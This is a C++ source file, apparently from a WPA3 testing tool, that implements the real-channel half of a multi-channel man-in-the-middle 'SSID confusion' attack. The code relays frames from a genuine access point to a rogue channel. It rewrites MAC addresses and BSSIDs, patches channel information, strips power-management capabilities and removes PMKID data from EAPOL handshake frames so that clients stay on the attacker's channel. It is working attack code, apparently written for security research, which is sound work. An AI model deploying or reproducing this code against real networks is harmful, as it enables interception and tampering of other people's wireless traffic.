#include "attacks/mc_mitm/mc_mitm.h"
#include "attacks/mc_mitm/ssid_confusion/ssid_helper.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "logger/error_log.h"
#include "net_parser/channel_defs.h"
#include "net_parser/dot11/dot11_defs.h"
#include "net_parser/eap_defs.h"
#include "net_parser/radiotap_defs.h"
#include "system/hw_capabilities.h"
namespace wpa3_tester::ssid_confusion {
using namespace std;
using namespace std::chrono;
void SsidConfusion::send_to_rogue(const frame_raw_t &raw) const {
	sock_rogue->send(ensure_radiotap(raw), netconfig.rogue_channel);
}
void SsidConfusion::handle_rx_real_chan(const frame_raw_t &raw) {
	if(raw.size() < radiotap::RT_HDR_SIZE) { return; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return; }
	const uint16_t freq = radiotap::get_channel_freq(raw, rt_len);
	if(freq && freq != dot11::channel_to_freq(netconfig.real_channel)) { return; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	const auto [addr1, addr2] = get_addrs(raw);
	if(addr2 == MacAddr() && h->type() != dot11::TYPE_CTRL) {
		log(LogLevel::DEBUG, "Real channel: Unknown frame type");
		return;
	}
	power_mgmt_response_real(addr2, raw);
	if(h->type() == dot11::TYPE_CTRL) { return; }
	if(h->type() == dot11::TYPE_MGMT && h->subtype() == dot11::MGMT_BEACON) { return; }
	if(h->type() == dot11::TYPE_MGMT && h->subtype() == dot11::MGMT_AUTH) {
		if(addr1 == MacAddr(rogue_sta.get(SK::mac))) {
			auto relayed = ensure_radiotap(raw);
			const size_t rt_len2 = radiotap::get_rt_len(relayed);
			if(relayed.size() >= rt_len2 + offsetof(dot11::MgmtHdr, addr2)) {
				ranges::copy(MacAddr(sta.get(SK::mac)).bytes,
					relayed.begin() + static_cast<ptrdiff_t>(rt_len2 + offsetof(dot11::MgmtHdr, addr1)));
			}
			rewrite_bssid_in_frame(relayed, rogue_ap.get(SK::mac));
			send_to_rogue(relayed);
			display_traffic(raw, "Real channel", "-- Auth relay to client");
		}
		return;
	}
	if(h->type() == dot11::TYPE_MGMT && (h->subtype() == dot11::MGMT_DEAUTH || h->subtype() == dot11::MGMT_DISASSOC)) {
		handle_disconnect_real(raw);
		return;
	}
#define SOLVE_OR_CONTINUE(handle_fun)                                                                                  \
	if(handle_fun) return;
	SOLVE_OR_CONTINUE(handle_probe_real(addr2, raw))
	SOLVE_OR_CONTINUE(handle_eapol_real(addr2, raw))
	SOLVE_OR_CONTINUE(handle_assoc_real(addr1, raw))
	SOLVE_OR_CONTINUE(handle_mgmt_action_real(addr1, raw))
#undef SOLVE_OR_CONTINUE
	if((addr1 == MacAddr(rogue_sta.get(SK::mac)) || addr2 == MacAddr(ap.get(SK::mac))) &&
		client_state.get_state() >= ClientState::Associated) {
		auto to_send = raw;
		strip_pmkid_kde(to_send);
		display_traffic(raw, "Real channel", " -- MitM'ing");
		send_to_rogue(to_send);
	}
}
FrameProcess SsidConfusion::handle_eapol_real(const MacAddr addr2, const frame_raw_t &raw) const {
	if(addr2 == ap.get(SK::mac) && is_eapol(raw)) {
		if(client_state.get_state() < ClientState::Associated) { return STOP; }
		const auto msg = get_eapol_msg_num(raw);
		if(msg == EapolMsg::Msg2 || msg == EapolMsg::Msg4) { return STOP; }
		if(msg == EapolMsg::Msg1) {
			frame_raw_t stripped = raw;
			if(strip_pmkid_in_assoc) {
				strip_pmkid_kde(stripped);
				display_traffic(raw, "Real channel", " [EAPOL 1/4, PMKID stripped] -- MitM'ing");
			} else {
				display_traffic(raw, "Real channel", " [EAPOL 1/4] -- MitM'ing");
			}
			send_to_rogue(stripped);
			return STOP;
		}
		if(msg == EapolMsg::Msg3) { return CONTINUE; }
		display_traffic(raw, "Real channel", " AP -> STA  -- MitM'ing ");
		send_to_rogue(raw);
		return STOP;
	}
	return CONTINUE;
}
FrameProcess SsidConfusion::handle_mgmt_action_real(const MacAddr addr1, const frame_raw_t &raw) const {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT || h->subtype() != dot11::MGMT_ACTION) { return CONTINUE; }
	if(addr1 != rogue_sta.get(SK::mac)) { return CONTINUE; }
	display_traffic(raw, "Real channel", " MGMT_ACTION -- relay to rogue");
	send_to_rogue(raw);
	return STOP;
}
FrameProcess SsidConfusion::handle_assoc_real(const MacAddr addr1, const frame_raw_t &raw) const {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT) { return CONTINUE; }
	if(h->subtype() == dot11::MGMT_ASSOC_RESP || h->subtype() == dot11::MGMT_REASSOC_RESP) {
		if(addr1 == rogue_sta.get(SK::mac) && client_state.get_state() >= ClientState::Associated) {
			log(LogLevel::DEBUG,
				"AssocResp: addr1={} rogue_sta={} state={}",
				addr1,
				rogue_sta.get(SK::mac),
				ClientState::state2str(client_state.get_state()));
			display_traffic(raw, "Real channel", " assoc resp -- relay to rogue");
			auto relayed = ensure_radiotap(raw);
			patch_ht_operation_in_frame(relayed, netconfig.rogue_channel.ch_num);
			strip_power_mgmt_caps(relayed);
			rewrite_bssid_in_frame(relayed, rogue_ap.get(SK::mac));
			send_to_rogue(relayed);
		}
		return STOP;
	}
	return CONTINUE;
}
FrameProcess SsidConfusion::handle_probe_real(const MacAddr addr2, const frame_raw_t &raw) {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT) { return CONTINUE; }
	if(h->subtype() == dot11::MGMT_PROBE_REQ || h->subtype() == dot11::MGMT_PROBE_RESP) {
		if(addr2 == sta.get(SK::mac) && client_state.get_state() < ClientState::Associated) {
			display_traffic(raw, "Real channel", " -- send CSA");
			client_state.update_state(ClientState::Sent_to_rogue);
		}
		return STOP;
	}
	return CONTINUE;
}
}
